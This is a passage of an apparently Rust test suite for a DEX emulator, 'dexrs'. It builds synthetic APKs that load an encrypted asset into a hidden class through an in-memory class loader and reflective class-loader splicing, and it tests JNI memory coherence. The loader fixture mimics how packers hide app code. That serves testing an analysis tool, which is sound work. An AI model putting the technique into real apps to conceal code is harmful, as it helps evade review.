        Object[] first = (Object[]) elements.get(ours), second = (Object[]) elements.get(theirs);
        Object[] all = (Object[]) java.lang.reflect.Array.newInstance(
            first.getClass().getComponentType(), first.length + second.length);
        System.arraycopy(first, 0, all, 0, first.length);
        System.arraycopy(second, 0, all, first.length, second.length);
        elements.set(ours, all);
        Class<?> c = ctx.getClassLoader().loadClass("hidden.Hidden");
        return c.getMethod("secret", String.class).invoke(null, "abc") + ":"
            + (Class.forName("hidden.Hidden") == c);
    }

    private static java.lang.reflect.Field field(Class<?> c, String name) throws Exception {
        java.lang.reflect.Field f = c.getDeclaredField(name);
        f.setAccessible(true);
        return f;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let stage1 = std::fs::read(&stage1_dex_path).unwrap();
    let axml = build_synthetic_pkg_axml("com.test.reload", 26);
    let apk = scratch.join("reload.apk");
    std::fs::write(
        &apk,
        stored_zip(&[
            (b"classes.dex", &stage1),
            (b"AndroidManifest.xml", &axml),
            (b"assets/p.bin", &enc),
        ]),
    )
    .unwrap();

    let common = [
        "eval",
        apk.to_str().unwrap(),
        "--method",
        "Lpkg/Loader;->run(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "context:",
        "--no-jdk-helper",
        "--fuel",
        "50000000",
        "--json",
    ];
    let run = dexrs(common);
    assert_eq!(
        run.code, 0,
        "stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );
    let report = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        report
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "{}",
        run.stdout
    );
    assert!(
        run.stdout
            .contains("cba-dalvik.system.InMemoryDexClassLoader:true"),
        "{}",
        run.stdout
    );

    let mut merged = common;
    merged[3] = "Lpkg/Loader;->merged(Landroid/content/Context;)Ljava/lang/String;";
    let run_merged = dexrs(merged);
    assert!(
        run_merged
            .stdout
            .contains("cba-dalvik.system.PathClassLoader:true"),
        "{} {}",
        run_merged.stdout,
        run_merged.stderr
    );

    // `--no-stage2` keeps the old behaviour: a refusal naming the captured class.
    let mut off: Vec<&str> = common.to_vec();
    off.push("--no-stage2");
    let run_off = dexrs(off);
    assert_eq!(run_off.code, 0, "stderr: {}", run_off.stderr);
    assert!(
        run_off
            .stdout
            .contains("stage-2 dynamic DEX class hidden.Hidden"),
        "{}",
        run_off.stdout
    );
}

#[cfg(all(feature = "vm", unix))]
#[test]
fn bridge_v5_unified_memory_and_coherence_end_to_end() {
    let Some(ndk_clang) = find_ndk_aarch64_clang() else {
        eprintln!("skipped: Android NDK aarch64-linux-android*-clang not available");
        return;
    };
    let runidbg_cli = std::env::var_os("RUNIDBG_CLI").map_or_else(
        || PathBuf::from("/opt/github/runidbg/target/debug/runidbg-cli"),
        PathBuf::from,
    );
    if !runidbg_cli.is_file() {
        eprintln!(
            "skipped: runidbg-cli not found at {}",
            runidbg_cli.display()
        );
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-bridge-v5");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "v5",
        "V5Demo.java",
        r#"
import java.io.*;
import java.nio.*;
import java.nio.channels.*;
public class V5Demo {
    public static int sharedStat = 1;
    public static ByteBuffer liveDirect;
    public static byte[] liveArr;
    static class Base {}
    static class Sub extends Base {
        int val;
        Sub() { this.val = 42; }
    }
    static {
        System.loadLibrary("v5demo");
    }
    public static void mutateFromJava() {
        sharedStat = 222;
        if (liveDirect != null) {
            liveDirect.put(1, (byte) 0x5A);
        }
        if (liveArr != null) {
            liveArr[1] = 0x33;
        }
    }
    public static boolean checkSame(ByteBuffer a, ByteBuffer b) {
        return a == b;
    }
    public static int readSubVal(Object o) {
        return ((Sub) o).val;
    }
    public static native String checkAll(ByteBuffer base, ByteBuffer slice, byte[] arr, int[] big, Object sub, String mappedPath);

    public static String run() throws Exception {
        ByteBuffer base = ByteBuffer.allocateDirect(64);
        base.put(0, (byte) 0x11);
        base.position(8);
        ByteBuffer slice = base.slice();
        base.position(0);
        slice.put(0, (byte) 0x22);
        liveDirect = base;

        byte[] arr = new byte[] { 1, 2, 3, 4 };
        liveArr = arr;

        int[] big = new int[16384];
        big[0] = 0x1234567;
        big[16383] = 0x7654321;

        String path = "/data/data/com.example.app/mmap_shared.bin";
        new File("/data/data/com.example.app").mkdirs();
        RandomAccessFile raf = new RandomAccessFile(path, "rw");
        FileChannel ch = raf.getChannel();
        MappedByteBuffer mbb = ch.map(FileChannel.MapMode.READ_WRITE, 0, 16);
        mbb.put(0, (byte) 0x41);
        mbb.put(1, (byte) 0x42);
        mbb.force();

        String res = checkAll(base, slice, arr, big, new Sub(), path);
        int b0 = base.get(0) & 0xff;
        int b1 = base.get(1) & 0xff;
        int b8 = base.get(8) & 0xff;
        int a0 = arr[0] & 0xff;
        int a1 = arr[1] & 0xff;
        int m0 = mbb.get(0) & 0xff;
        int m1 = mbb.get(1) & 0xff;
        int m2 = mbb.get(2) & 0xff;
        ch.close();
        raf.close();
        return res
            + "|base=" + b0 + "," + b1 + "," + b8
            + "|arr=" + a0 + "," + a1
            + "|stat=" + sharedStat
            + "|mmap=" + m0 + "," + m1 + "," + m2;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac/d8 unavailable");
        return;
    };

    let c_src = scratch.join("v5demo.c");
    std::fs::write(
        &c_src,
        r#"
#include <jni.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/wait.h>

static jbyteArray g_arr = NULL;

JNIEXPORT jstring JNICALL Java_V5Demo_checkAll(
    JNIEnv *env, jclass cls,
    jobject base, jobject slice,
    jbyteArray arr, jintArray big,
    jobject sub, jstring mappedPath)
{
    uint8_t *bp = (uint8_t *)(*env)->GetDirectBufferAddress(env, base);
    jlong bcap = (*env)->GetDirectBufferCapacity(env, base);
    uint8_t *sp = (uint8_t *)(*env)->GetDirectBufferAddress(env, slice);
    jlong scap = (*env)->GetDirectBufferCapacity(env, slice);
    int alias_ok = (bp != NULL && sp == bp + 8 && bcap == 64 && scap == 56 && bp[0] == 0x11 && sp[0] == 0x22);

    // Hierarchy hooks: GetSuperclass, IsAssignableFrom, IsInstanceOf
    jclass sub_cls = (*env)->FindClass(env, "V5Demo$Sub");
    jclass base_cls = (*env)->FindClass(env, "V5Demo$Base");
    jclass sup = (*env)->GetSuperclass(env, sub_cls);
    int hier_ok = (sup != NULL
        && (*env)->IsAssignableFrom(env, sub_cls, base_cls) == JNI_TRUE
        && (*env)->IsAssignableFrom(env, base_cls, sub_cls) == JNI_FALSE
        && (*env)->IsInstanceOf(env, sub, base_cls) == JNI_TRUE);

    // AllocObject + <init>
    jobject sub2 = (*env)->AllocObject(env, sub_cls);
    jmethodID init_id = (*env)->GetMethodID(env, sub_cls, "<init>", "()V");
    (*env)->CallVoidMethod(env, sub2, init_id);
    jmethodID read_sub = (*env)->GetStaticMethodID(env, cls, "readSubVal", "(Ljava/lang/Object;)I");
    int alloc_ok = ((*env)->CallStaticIntMethod(env, cls, read_sub, sub2) == 42);

    // Static field coherence + direct buffer & array callback coherence
    jfieldID fid = (*env)->GetStaticFieldID(env, cls, "sharedStat", "I");
    (*env)->SetStaticIntField(env, cls, fid, 111);
    jint before_stat = (*env)->GetStaticIntField(env, cls, fid);

    // GlobalRef IsSameObject on repeated byte[]
    if (g_arr == NULL) g_arr = (jbyteArray)(*env)->NewGlobalRef(env, arr);
    int same_arr = ((*env)->IsSameObject(env, g_arr, arr) == JNI_TRUE);

    // Mutate direct buffer + byte[] before Java callback
    bp[0] = 0x77;
    jbyte v0 = 0x66;
    (*env)->SetByteArrayRegion(env, arr, 0, 1, &v0);

    jmethodID mut = (*env)->GetStaticMethodID(env, cls, "mutateFromJava", "()V");
    (*env)->CallStaticVoidMethod(env, cls, mut);
    jint after_stat = (*env)->GetStaticIntField(env, cls, fid);
    jbyte after_a1 = 0;
    (*env)->GetByteArrayRegion(env, arr, 1, 1, &after_a1);
    int cb_ok = (before_stat == 111 && after_stat == 222 && bp[1] == 0x5A && after_a1 == 0x33);

    // Large int[] (> 8 KiB) binary spill round-trip
    jint i_first = 0, i_last = 0;
    (*env)->GetIntArrayRegion(env, big, 0, 1, &i_first);
    (*env)->GetIntArrayRegion(env, big, 16383, 1, &i_last);
    int big_ok = (i_first == 0x1234567 && i_last == 0x7654321);

    // NewDirectByteBuffer identity + munmap -> detached
    void *nb = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    int nb_ok = 0;
    if (nb != MAP_FAILED) {
        ((uint8_t *)nb)[0] = 0x44;
        jobject db1 = (*env)->NewDirectByteBuffer(env, nb, 16);
        jobject db2 = (*env)->NewDirectByteBuffer(env, nb, 16);
        jmethodID same_fn = (*env)->GetStaticMethodID(env, cls, "checkSame", "(Ljava/nio/ByteBuffer;Ljava/nio/ByteBuffer;)Z");
        jboolean is_same = (*env)->CallStaticBooleanMethod(env, cls, same_fn, db1, db2);
        nb_ok = (is_same == JNI_TRUE);
        munmap(nb, 4096);
    }

    // FileChannel.map(READ_WRITE) <-> native mmap(MAP_SHARED)
    int mmap_ok = 0;
    const char *mpath = (*env)->GetStringUTFChars(env, mappedPath, NULL);
    int fd = open(mpath, O_RDWR);
    if (fd >= 0) {
        uint8_t *mp = (uint8_t *)mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
        if (mp != MAP_FAILED) {
            if (mp[0] == 0x41 && mp[1] == 0x42) {
                mp[1] = 0x58;
                mp[2] = 0x59;
                msync(mp, 4096, MS_SYNC);
                mmap_ok = 1;
            }
            munmap(mp, 4096);
        }
        close(fd);
    }
    (*env)->ReleaseStringUTFChars(env, mappedPath, mpath);

    // fork() COW isolation: child edits must NOT leak to parent.
    pid_t pid = fork();
    if (pid == 0) {
        bp[0] = 0xEE;
        jbyte cv = 0xEE;
        (*env)->SetByteArrayRegion(env, arr, 0, 1, &cv);
        (*env)->SetStaticIntField(env, cls, fid, 999);
        _exit(0);
    }
    int status = 0;
    waitpid(pid, &status, 0);
    jbyte parent_a0 = 0;
    (*env)->GetByteArrayRegion(env, arr, 0, 1, &parent_a0);
    int fork_ok = (bp[0] == 0x77 && (uint8_t)parent_a0 == 0x66 && (*env)->GetStaticIntField(env, cls, fid) == 222);

    char out[256];
    snprintf(out, sizeof(out),
        "alias=%d|hier=%d|alloc=%d|same=%d|cb=%d|big=%d|nb=%d|mmap_n=%d|fork=%d",
        alias_ok, hier_ok, alloc_ok, same_arr, cb_ok, big_ok, nb_ok, mmap_ok, fork_ok);
    return (*env)->NewStringUTF(env, out);
}
"#,
    )
    .unwrap();

    let so_path = scratch.join("libv5demo.so");
    let cc_out = Command::new(&ndk_clang)
        .args(["-shared", "-fPIC", "-O2", "-o"])
        .arg(&so_path)
        .arg(&c_src)
        .output()
        .unwrap();
    assert!(
        cc_out.status.success(),
        "NDK clang failed: {}",
        String::from_utf8_lossy(&cc_out.stderr)
    );

    let apk_path = scratch.join("v5demo.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &std::fs::read(&dex_path).unwrap()),
            (
                b"lib/arm64-v8a/libv5demo.so",
                &std::fs::read(&so_path).unwrap(),
            ),
        ]),
    )
    .unwrap();
    let cli_s = runidbg_cli.to_str().unwrap();
    let apk_s = apk_path.to_str().unwrap();

    let run = dexrs([
        "eval",
        apk_s,
        "--runidbg-path",
        cli_s,
        "--method",
        "LV5Demo;->run()Ljava/lang/String;",
        "--no-jdk-helper",
        "--fuel",
        "50000000",
        "--json",
    ]);
    assert_eq!(
        run.code, 0,
        "stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    let val = parsed
        .get("value")
        .and_then(|v| dexrs_plugin::WireValue::from_json(v).ok())
        .and_then(|w| match w {
            dexrs_plugin::WireValue::String(u) => Some(String::from_utf16_lossy(&u)),
            _ => None,
        })
        .unwrap_or_default();
    assert_eq!(
        val,
        "alias=1|hier=1|alloc=1|same=1|cb=1|big=1|nb=1|mmap_n=1|fork=1|base=119,90,34|arr=102,51|stat=222|mmap=65,88,89",
        "full stdout: {}\nstderr: {}",
        run.stdout,
        run.stderr
    );

    // Verify `dex.reloadStage2()` resets regions and handles cleanly over the same bridge.
    let script_path = scratch.join("reload.js");
    std::fs::write(
        &script_path,
        r#"
const r1 = dex.call("LV5Demo;->run()Ljava/lang/String;");
dex.reloadStage2({ scanNative: false });
const r2 = dex.call("LV5Demo;->run()Ljava/lang/String;");
const s1 = String(r1 || "");
const s2 = String(r2 || "");
if (!s1.includes("alias=1|hier=1|alloc=1|same=1|cb=1|big=1|nb=1|mmap_n=1|fork=1")) {
  throw new Error("unexpected r1: " + s1);
}
if (!s2.includes("alias=1|hier=1|alloc=1|") || !s2.includes("|cb=1|big=1|nb=1|mmap_n=1|fork=1|base=119,90,34|arr=102,51|stat=222|mmap=65,88,89")) {
  throw new Error("unexpected r2: " + s2);
}
"#,
    )
    .unwrap();
    let run_s = dexrs([
        "eval",
        apk_s,
        "--runidbg-path",
        cli_s,
        "--script",
        script_path.to_str().unwrap(),
        "--no-jdk-helper",
        "--json",
    ]);
    assert_eq!(
        run_s.code, 0,
        "script stderr: {}\nstdout: {}",
        run_s.stderr, run_s.stdout
    );
}
